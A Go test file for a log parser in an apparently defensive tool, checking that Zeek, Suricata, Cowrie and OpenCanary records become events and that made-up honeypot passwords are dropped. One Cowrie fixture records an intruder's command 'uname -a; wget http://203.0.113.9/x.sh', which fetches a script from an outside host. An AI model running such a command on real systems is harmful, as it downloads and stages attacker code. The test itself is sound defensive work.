package sensorlog

import (
	"encoding/json"
	"strconv"
	"strings"
	"testing"

	"github.com/sjgmdcx/artexxetra/defensive/internal/event"
)

// The lines are what Zeek 8 and Suricata 8 wrote for made-up traffic, shortened.
func TestALongNameIsMarkedAndNotKeptWhole(t *testing.T) {
	read := func(label string) *event.Flow {
		e, err := Parse(`{"ts":1798285227,"id.orig_h":"10.0.0.5","id.resp_h":"10.0.0.53","id.resp_p":53,"proto":"udp","query":"` + label + `.t.tunnel.example"}`)
		if err != nil {
			t.Fatal(err)
		}
		return e.Flow
	}
	a, b := read("j2wxgkiydb3u5pvzsa6ncmf73o2twgqt4zpiybp5xvyjekwv"), read("j2wxgkiydb3u5pvzsa6ncmf73o2twgqt4zpiybp5xvyjekww")
	if a.Note != event.LongName || a.Object == b.Object || len(a.Object) > 50 || !strings.HasPrefix(a.Object, "j2wxgk~") || !strings.HasSuffix(a.Object, ".t.tunnel.example") {
		t.Errorf("got %+v and %+v", a, b)
	}
}

func TestParse(t *testing.T) {
	tests := []struct {
		name, line           string
		kind                 event.Kind
		action, object, note string
		port                 int
	}{
		{"zeek probe", `{"ts":1798285227.961,"id.orig_h":"198.51.100.9","id.resp_h":"10.0.0.5","id.resp_p":1000,"proto":"tcp","conn_state":"REJ"}`, event.KindNet, "dropped", "", "", 1000},
		{"zeek connection", `{"ts":1798285227.974,"id.orig_h":"10.0.0.5","id.resp_h":"203.0.113.5","id.resp_p":443,"proto":"tcp","conn_state":"SF"}`, event.KindSensor, event.Connection, "", "", 443},
		{"zeek lookup", `{"ts":1798285227.956,"id.orig_h":"10.0.0.5","id.resp_h":"203.0.113.53","id.resp_p":53,"proto":"udp","query":"WWW.Example.com","qtype_name":"A"}`, event.KindSensor, event.Lookup, "www.example.com", "", 53},
		{"zeek handshake", `{"ts":1798285227.97,"id.orig_h":"10.0.0.5","id.resp_h":"203.0.113.5","id.resp_p":443,"version":"TLSv12","cipher":"TLS_X","server_name":"updates.beacon.example","validation_status":"self signed certificate"}`, event.KindSensor, event.Handshake, "updates.beacon.example", "self-signed certificate", 443},
		{"suricata probe", `{"timestamp":"2026-12-26T11:40:27.956094+0000","event_type":"flow","src_ip":"198.51.100.9","dest_ip":"10.0.0.5","dest_port":1022,"proto":"TCP","flow":{"start":"2026-12-26T11:40:27.961649+0000"},"tcp":{"tcp_flags_ts":"02","tcp_flags_tc":"14"}}`, event.KindNet, "dropped", "", "", 1022},
		{"suricata connection", `{"timestamp":"2026-12-26T11:40:28.000000+0000","event_type":"flow","src_ip":"10.0.0.5","dest_ip":"203.0.113.5","dest_port":443,"proto":"TCP","flow":{"start":"2026-12-26T11:40:27.961649+0000"},"tcp":{"tcp_flags_ts":"1b","tcp_flags_tc":"1b"}}`, event.KindSensor, event.Connection, "", "", 443},
		{"suricata lookup", `{"timestamp":"2026-12-26T11:40:27.956806+0000","event_type":"dns","src_ip":"10.0.0.5","dest_ip":"203.0.113.53","dest_port":53,"proto":"UDP","dns":{"version":3,"type":"request","queries":[{"rrname":"mail.example.org","rrtype":"A"}]}}`, event.KindSensor, event.Lookup, "mail.example.org", "", 53},
		{"suricata 7 lookup", `{"timestamp":"2026-12-26T11:40:27.956806+0000","event_type":"dns","src_ip":"10.0.0.5","dest_ip":"203.0.113.53","dest_port":53,"proto":"UDP","dns":{"type":"query","rrname":"mail.example.org"}}`, event.KindSensor, event.Lookup, "mail.example.org", "", 53},
		{"suricata handshake", `{"timestamp":"2026-12-26T11:40:27.975644+0000","event_type":"tls","src_ip":"10.0.0.5","dest_ip":"203.0.113.5","dest_port":443,"proto":"TCP","tls":{"subject":"CN=a","issuerdn":"CN=a","sni":"a.example"}}`, event.KindSensor, event.Handshake, "a.example", "self-signed certificate", 443},
		{"suricata alert", `{"timestamp":"2026-12-26T11:40:27.961840+0000","event_type":"alert","src_ip":"10.0.0.5","dest_ip":"203.0.113.5","dest_port":4444,"proto":"TCP","alert":{"signature":"LOCAL connection to port 4444","severity":1}}`, event.KindSensor, event.Signature, "", "LOCAL connection to port 4444", 4444},
	}
	for _, test := range tests {
		e, err := Parse(test.line)
		if err != nil {
			t.Errorf("%s: %v", test.name, err)
			continue
		}
		if f := e.Flow; e.Kind != test.kind || f.Action != test.action || f.Object != test.object || f.Note != test.note || f.Port != test.port || e.Time.Year() != 2026 {
			t.Errorf("%s: got %s %+v at %s", test.name, e.Kind, f, e.Time)
		}
	}
	for _, line := range []string{
		"", "not JSON", "{}",
		`{"event_type":"stats","timestamp":"2026-12-26T11:40:27.961840+0000"}`,
		`{"event_type":"alert","timestamp":"2026-12-26T11:40:27.961840+0000","src_ip":"10.0.0.5","dest_ip":"10.0.0.6","alert":{"signature":"SURICATA note","severity":3}}`,
		`{"ts":1798285227,"id.orig_h":"10.0.0.5","id.resp_h":"10.0.0.53","id.resp_p":53,"query":"5.0.0.10.in-addr.arpa","qtype_name":"PTR"}`,
		`{"ts":1798285227,"id.orig_h":"nowhere","id.resp_h":"10.0.0.53","conn_state":"SF"}`,
	} {
		if e, err := Parse(line); err == nil {
			t.Errorf("%q was read as %+v", line, e)
		}
	}
}

// The lines are what Cowrie 3.1 and OpenCanary 0.9 wrote, shortened.
func TestParseHoneypots(t *testing.T) {
	for line, want := range map[string]string{
		`{"eventid":"cowrie.session.connect","src_ip":"192.0.2.9","dst_ip":"10.0.0.5","dst_port":2222,"protocol":"ssh","timestamp":"2026-12-26T12:57:55.590144Z"}`:                                                                       "2222 connected",
		`{"eventid":"cowrie.login.success","src_ip":"192.0.2.9","dst_ip":"10.0.0.5","dst_port":2222,"username":"root","password":"Made-Up-123","timestamp":"2026-12-26T12:57:55.655811Z"}`:                                               "2222 tried to sign in as root",
		`{"eventid":"cowrie.command.input","src_ip":"192.0.2.9","dst_ip":"10.0.0.5","dst_port":2222,"input":"uname -a; wget http://203.0.113.9/x.sh","timestamp":"2026-12-26T12:57:55.660487Z"}`:                                         "2222 ran uname -a; wget http://203.0.113.9/x.sh",
		`{"dst_host":"10.0.0.5","dst_port":2121,"logdata":{"PASSWORD":"Made-Up-123","USERNAME":"admin"},"logtype":2000,"node_id":"c","src_host":"192.0.2.9","utc_time":"2026-12-26 12:57:24.237648"}`:                                    "2121 tried to sign in as admin",
		`{"dst_host":"10.0.0.5","dst_port":6380,"logdata":{"ARGS":"Made-Up-123","CMD":"AUTH"},"logtype":17001,"node_id":"c","src_host":"192.0.2.9","utc_time":"2026-12-26 12:57:24.244851"}`:                                             "6380 sent AUTH",
		`{"dst_host":"10.0.0.5","dst_port":8081,"logdata":{"HOSTNAME":"x","PATH":"/index.html","SKIN":"nasLogin","USERAGENT":"curl/8.5.0"},"logtype":3000,"node_id":"c","src_host":"192.0.2.9","utc_time":"2026-12-26 12:57:24.211957"}`: "8081 asked for /index.html",
	} {
		e, err := Parse(line)
		if err != nil {
			t.Errorf("%s: %v", want, err)
			continue
		}
		got := strconv.Itoa(e.Flow.Port) + " " + e.Flow.Note
		all, _ := json.Marshal(e)
		if got != want || e.Flow.Action != event.Honeypot || e.Source.String() != "192.0.2.9" || e.Time.Year() != 2026 || strings.Contains(string(all), "Made-Up") {
			t.Errorf("got %q in %s, want %q", got, all, want)
		}
	}
	for _, line := range []string{
		`{"eventid":"cowrie.session.closed","src_ip":"192.0.2.9","timestamp":"2026-12-26T12:57:55.670064Z"}`,
		`{"dst_host":"","dst_port":-1,"logdata":{"msg":{"logdata":"Added service"}},"logtype":1001,"src_host":"","utc_time":"2026-12-26 12:56:33.312985"}`,
	} {
		if e, err := Parse(line); err == nil {
			t.Errorf("%s was read as %+v", line, e.Flow)
		}
	}
}
